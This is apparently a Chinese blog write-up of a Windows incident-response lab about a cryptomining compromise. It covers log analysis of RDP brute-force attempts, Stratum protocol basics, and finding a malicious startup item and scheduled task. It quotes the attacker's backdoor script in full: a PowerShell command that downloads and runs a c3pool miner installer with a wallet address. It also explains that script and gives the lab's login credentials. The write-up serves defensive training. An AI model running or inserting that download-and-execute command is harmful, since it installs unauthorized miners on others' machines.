+++
date = '2026-12-15T21:52:37+08:00'
draft = false
title = '知攻善防-挖矿事件win2022'
+++

好的解题文章：https://developer.cloud.tencent.com/developer/article/2487423

登录
administrator  /  zgsf@123

## 解题要求 前置知识

![image-20261215192950495](image-20261215192950495.png)

解析：

挖矿程序：
主要目的是利用目标服务器的 CPU / GPU 资源进行加密货币挖矿。导致服务器/系统的cpu占用过高

挖矿程序的MD5

找到挖矿程序，然后计算其MD5值

```
linux：
md5sum 文件名
windows：
certutil -hashfile 文件名 MD5
```

矿池：

多个矿工共同参与挖矿，由矿池统一协调计算任务，并按照贡献分配收益。挖矿程序运行后，通常会连接矿池服务器。

**Stratum(v1)协议**

这是目前比特币、莱特币等主流矿池最广泛使用的协议。它基于 TCP 长连接，数据以 **JSON-RPC 2.0** 格式封装，明文传输特征明显。

通信流程：

**1. 矿工向矿池发送订阅请求**

常见方法：

```
mining.subscribe
```

作用：向矿池订阅挖矿服务，建立矿工与矿池之间的通信关系。

**2. 矿工向矿池发送身份认证**

常见方法：

```
mining.authorize
```

作用：矿工向矿池提交矿工账号、钱包地址或 Worker 名称等身份信息。

**3. 矿池下发挖矿任务**

常见方法：

```
mining.notify
```

作用：矿池向矿工下发新的工作任务。

**4. 矿工提交计算结果**

常见方法：

```
mining.submit
```

作用：矿工将计算得到的有效工作结果（Share）提交给矿池。

注意：Share 是矿池用来衡量矿工工作贡献的有效计算结果，不代表每次提交都挖到了一个完整区块。

## 解题wp

### windows日志分析

打开windows事件查看器

eventvwr.msc  进行事件id筛选 4625登录失败日志

![image-20261215201539887](image-20261215201539887.png)

就能看到攻击者开始爆破登陆的时间 2024/5/21 20:00

攻击者的ip为 192.168.115.131

**确认攻击端口**

通过大量的爆破登录 在根据

```
netstat -ano | findstr "3389"
```

![image-20261215204753848](image-20261215204753848.png)

看到3389远程登录服务正在监听

攻击路径：外部主机反复猜测 `Administrator` 密码 → 猜中后通过 RDP 登录 → 下载并配置挖矿程序。

还可以注意到的是，桌面上放的DMZ服务器账号密码，多个服务器的密码都是相同的弱密码，可能是通过密码喷洒完成的PDR远程登录

### 定时任务/启动项查询

**挖矿程序的MD5**

打开任务管理器 看到异常内存占用程序 

![image-20261215205132713](image-20261215205132713.png)

然后定位到异常程序的位置 

使用`certutil -hashfile "文件" MD5`来计算MD5值 

![image-20261215210047542](image-20261215210047542.png)

**分析后门脚本 并计算其MD5值**

**查启动项**

msinfo32来打开系统信息 ，在启动程序里面看看疑惑文件

![image-20261215210511068](image-20261215210511068.png)

就可以找到个system.bat 这个后门文件

**查看定时任务**

taskschd.msc

![image-20261215210748841](image-20261215210748841.png)

这个定时任务同样执行的操作就是运行system.bat 

**脚本分析 计算其MD5**

通过文本编辑 只读查看后门脚本文件

![image-20261215211101422](image-20261215211101422.png)

然后计算其MD5值

```
certutil -hashfile "C:\Users\Administrator\AppData\systems.bat" MD5
```

![image-20261215211522724](image-20261215211522724.png)

```
powershell -Command "$wc = New-Object System.Net.WebClient; $tempfile = [System.IO.Path]::GetTempFileName(); $tempfile += '.bat'; $wc.DownloadFile('https://download.c3pool.org/xmrig_setup/raw/master/setup_c3pool_miner.bat', $tempfile); & $tempfile 4APXVhukGNiR5kqqVC7jwiVaa5jDxUgPohEtAyuRS1uyeL6K1LkkBy9SKx5W1M7gYyNneusud6A8hKjJCtVbeoFARuQTu4Y; Remove-Item -Force $tempfile"
```

脚本讲解

| 片段                                                         | 作用                                                         |
| ------------------------------------------------------------ | ------------------------------------------------------------ |
| `powershell -Command "..."`                                  | 批处理文件启动 PowerShell，执行引号里的整串命令。            |
| `$wc = New-Object System.Net.WebClient`                      | 创建一个能够下载网络文件的对象，保存为变量 $wc。             |
| `$tempfile = [System.IO.Path]::GetTempFileName()`            | 在系统临时目录生成一个临时文件，并把路径保存到 $tempfile。   |
| `$tempfile += '.bat'`                                        | 在路径末尾追加 `.bat`，让接下来下载的内容作为批处理脚本使用。严格说，原先生成的临时文件与这个追加后缀的路径是两个文件名。 |
| `$wc.DownloadFile('https://download.c3pool.org/.../setup_c3pool_miner.bat', $tempfile)` | 把远程的 **挖矿部署脚本**下载到追加了 `.bat` 的临时路径。这个 URL 是**下载地址**，不能直接当成实际矿池地址。 |
| `& $tempfile 4APXV...QTu4Y`                                  | `&` 是 PowerShell 的调用运算符：执行刚下载的 `.bat`，并把后面那串长字符作为参数传给它。这串字符是**挖矿钱包地址**，用于配置收益归属。 |
| `Remove-Item -Force $tempfile`                               | 下载的脚本运行返回后，删除那份临时 `.bat`。它**不会删除**原来的 `systems.bat`，也不会删除已经部署的挖矿程序。 |

```
systems.bat 被触发
    → 启动 PowerShell
    → 下载 c3pool 的部署脚本
    → 带着钱包地址运行部署脚本
    → 删除临时下载文件
```

执行脚本传入的钱包地址：

4APXVhukGNiR5kqqVC7jwiVaa5jDxUgPohEtAyuRS1uyeL6K1LkkBy9SKx5W1M7gYyNneusud6A8hKjJCtVbeoFARuQTu4Y

```
C:\Users\Administrator\AppData\systems.bat
        ↓ 下载并运行安装脚本
临时目录中的 setup_c3pool_miner.bat
        ↓ 下载、解压和配置挖矿程序
C:\Users\Administrator\c3pool\
        ├─ xmrig.exe       ← 挖矿程序
        ├─ config.json     ← 矿池和钱包配置
        └─ nssm.exe 等     ← 服务运行相关文件
```

到下载的c3pool文件目录去查看配置文件

![image-20261215214757896](image-20261215214757896.png)

看到url 和user 

